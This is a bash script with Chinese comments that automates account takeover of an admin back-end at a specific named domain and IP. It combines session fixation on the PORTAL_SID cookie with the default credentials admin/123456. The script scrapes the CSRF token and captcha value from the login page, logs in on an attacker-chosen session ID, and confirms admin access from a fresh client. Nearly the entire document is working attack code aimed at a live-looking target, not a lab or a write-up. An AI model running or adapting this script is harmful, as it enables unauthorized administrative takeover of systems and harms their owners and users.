#!/bin/bash
# PORTAL_SID 会话固定 + 默认口令 admin/123456 -> 管理员后台接管（端到端）
# 只在"不回置/不轮换 SID"的节点上成立：先确认 h1/h2 均无 Set-Cookie
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'
H=b472x.com
IP=${1:-64.118.147.17}
SID=${2:-attackerfixedsid12345678}
D=$(mktemp -d)

r(){ curl -sk --resolve "$H:443:$IP" -A "$UA" -b "PORTAL_SID=$SID" "$@"; }

echo "== [0] 节点 / SID 采纳基线 =="
r -D "$D/h1.txt" -o "$D/s1.html" -w 'GET %{http_code} %{size_download}\n' "https://$H/admin/login.php"
grep -qi '^set-cookie:' "$D/h1.txt" \
  && { echo "[!] 本节点回置了 SID，固定链不成立，换 IP 重试"; exit 1; } \
  || echo "[+] 无 Set-Cookie：客户端 SID 被采纳"

CS=$(grep -oP 'name="csrf" value="\K[^"]+' "$D/s1.html")
CP=$(grep -oP 'captchaBtn[^>]*>\K[0-9]{4}' "$D/s1.html")
[ -z "$CS" ] || [ -z "$CP" ] && { echo "[!] 取 csrf/captcha 失败"; exit 1; }

echo "== [1] 在该 SID 上提交默认口令（2s 内） =="
r -D "$D/h2.txt" -o "$D/s2.body" -w 'POST %{http_code} -> %{redirect_url}\n' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary "csrf=$CS&username=admin&password=123456&captcha=$CP" \
  "https://$H/admin/login.php"

grep -qi '^set-cookie:' "$D/h2.txt" \
  && { echo "[!] 登录后重生成 SID，攻击者已知 SID 失效"; exit 1; } \
  || echo "[+] 登录成功且不轮换 SID"

echo "== [2] 全新客户端：只带已知 SID 取后台 =="
curl -sk -o "$D/s3.html" -w 'GET %{http_code} %{size_download}\n' \
  --resolve "$H:443:$IP" -A "$UA" -b "PORTAL_SID=$SID" "https://$H/admin/index.php"

grep -oE '概览 · 用户后台|用户名|角色|用户ID' "$D/s3.html" | sort -u
echo "产物: $D"

# 判据：POST 302 -> /admin/index.php?page=overview 且无 Set-Cookie；
#      GET /admin/index.php 200 + 「概览 · 用户后台」+ 用户名 admin / 角色 admin / 用户ID 1